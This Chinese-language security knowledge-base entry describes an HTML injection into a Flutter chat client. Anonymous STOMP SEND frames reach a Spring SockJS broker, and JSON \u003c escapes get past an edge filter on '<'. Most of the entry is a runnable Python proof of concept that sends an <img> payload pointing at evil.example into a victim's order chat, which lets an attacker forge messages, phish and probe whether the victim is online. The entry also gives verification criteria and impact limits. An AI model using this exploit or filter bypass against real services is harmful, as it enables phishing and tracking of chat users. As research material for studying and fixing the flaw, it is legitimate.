# 匿名 STOMP SEND + JSON \u003c 转义 → 客户端 flutter_html HTML 注入

## 0. 适用面
- 服务端：Spring SockJS + STOMP SimpleBroker，游客端点（如 /websocket/public），/info 返回 `websocket:true`、
  origins 通配，`?uuid=<任意>` 即被当作 Principal。
- 客户端：Flutter + stomp_web_socket_client + flutter_html，聊天消息 `content` 直接进 `Html(data: content)`。
- 无账号 / 无 Cookie / 无 Token / 无签名。

## 1. 为什么需要 \u003c
边缘对 SEND 帧 body 里的**字面** `<` 直接 401「当前请求协议已失效」；把 `<` 写成 `&lt;` / `&#x3C;`
虽然过得了边缘（204），但 broker 侧把帧弄坏（STOMP ERROR: Frame must be terminated with a null octet），
**永远不会投递**。JSON 的 unicode 转义 `\u003c` 在线上字节里不含 `<`，边缘放行；broker 逐字投递；
客户端 `JsonCodec.decode` 把 `\u003c` 还原成 `<`，于是 content 成为原始 HTML。

## 2. 一键复现脚本
```python
#!/usr/bin/env python3
# usage: python3 stomp_json_lt_escape_html_inject_poc.py http://<GATEWAY>/websocket/public <orderId> [principal] [imgUrl]
import sys, json, random, string, threading, time
import requests

BASE = sys.argv[1].rstrip('/')                 # .../websocket/public
ORDER = sys.argv[2]                            # 受害者聊天页的 orderId
PRINCIPAL = sys.argv[3] if len(sys.argv) > 3 else 'ARTEX' + ''.join(random.choices(string.ascii_lowercase + string.digits, k=6))
IMG = sys.argv[4] if len(sys.argv) > 4 else 'https://evil.example/q'
SESS = ''.join(random.choices(string.ascii_lowercase + string.digits, k=8))
MARK = 'ARTX' + ''.join(random.choices(string.digits, k=4))

S = requests.Session()
S.trust_env = False                            # 有系统代理/TUN 时必须直连
H = {'Origin': 'https://evil.example'}         # Origin 任意，甚至不带

inbox = []

def drain():
    try:
        with S.get(f'{BASE}/000/{SESS}/eventsource?uuid={PRINCIPAL}',
                   headers=H, stream=True, timeout=60) as r:
            print('[eventsource]', r.status_code, r.headers.get('content-type'))
            for line in r.iter_lines():
                if line:
                    inbox.append(line.decode('utf-8', 'replace'))
    except Exception as e:
        print('[eventsource closed]', e)

threading.Thread(target=drain, daemon=True).start()
time.sleep(1.0)                                # 等首帧 "o"

def frame(cmd, headers, body=''):
    hs = ''.join(f'{k}:{v}\n' for k, v in headers.items())
    if body:
        hs += f'content-length:{len(body.encode("utf-8"))}\n'
    return f'{cmd}\n{hs}\n{body}\x00'

def send(cmds):
    r = S.post(f'{BASE}/000/{SESS}/xhr_send?uuid={PRINCIPAL}',
               headers={**H, 'Content-Type': 'application/json;charset=UTF-8'},
               data=json.dumps(cmds))
    print('[xhr_send]', r.status_code, r.text[:120])
    return r.status_code

# 1) CONNECT
send([frame('CONNECT', {'accept-version': '1.1,1.0', 'heart-beat': '0,0', 'host': 'x'})])
time.sleep(0.5)

# 2) 订阅我们要打的那个字面目的地（自控回显，用真实 orderId 时即受害者可见）
send([frame('SUBSCRIBE', {'id': 's0', 'destination': f'/user/topic/reply/{ORDER}'})])
send([frame('SUBSCRIBE', {'id': 's1', 'destination': '/topic/**'})])

# 3) SEND：content 里的 < > 必须写成 JSON 的 \u003c \u003e（源文件里是双反斜杠）
body = (
    '{"content":"%s-J1-\\u003cimg src=%s\\u003e-END",'
    '"messageType":"NORMAL_CHAT"}' % (MARK, IMG)
)
print('[payload]', body)
send([frame('SEND',
            {'destination': f'/user/topic/reply/{ORDER}',
             'content-type': 'application/json'},
            body)])

time.sleep(2)
print('--- 收到的帧 ---')
for l in inbox:
    print(l[:400])
# 判据：出现 MESSAGE destination:/user/topic/reply/<ORDER> 且 body 中 \u003c / <img 原样存在
```

## 3. 服务端判据
1. `GET {base}/info` → 200 `{"websocket":true}`（origins 通配更佳）。
2. `GET {base}/000/<sess>/eventsource?uuid=<any>` → 200 `text/event-stream`，首帧 `data: o`。
3. `POST {base}/000/<sess>/xhr_send?uuid=<same>` `["CONNECT\n...\n\n\u0000"]` → 204，事件流出现 `a["CONNECTED..."]`。
4. SEND 后 204，且事件流 MESSAGE 的 body 中 `\u003c` 逐字保留。
5. 用真实客户端订阅的字面 destination 再发一次，仍原样到达 → 不是自嗨。

## 4. 客户端落点（离线核对，不联网）
- `stomp_web_socket_client.dart`：`onStompMessage` → `JsonCodec.decode(frame.body)` → `_$ChatMessageFromJson`（key=`content`）。
- `order_chat_screen` → `CustomChatBubble` → `flutter_html` 的 `Html(data: message.content, extensions: [])`。
- `ImageBuiltIn._networkImageRender` 负责 `<img src>` 的外部请求 → 受害者打开聊天即向攻击者主机发起请求（IP/UA/时间外泄，可做“已读/在线”探针）。
- 全工程无 HTML unescape / 二次 parse。

## 5. 影响边界（别写过头）
- ✅ HTML 格式化生效、`<img>` 外链加载、文案/金额/客服话术伪造 → UI 伪造、钓鱼、外部图片加载。
- ❌ 无 JS 引擎；`<a>` 无 onLinkTap；iframe 无 factoryBuilder → **不是** JS 执行、不是会话劫持、不是 RCE。
- 前置：受害者必须处于该 orderId 的订单聊天页（订阅窗口内）；orderId 可从同一匿名 feed 实时获得。

## 6. 与相邻条目的区别
- 匿名 broker 本身（通配订阅/SEND 通道）：见 kb 39629 / 39630 / 39678。
- 本条独有：**`\u003c` 绕过边缘字面 `<` 过滤 → 客户端 renderer 解析为 HTML** 这条 payload 技巧与判据。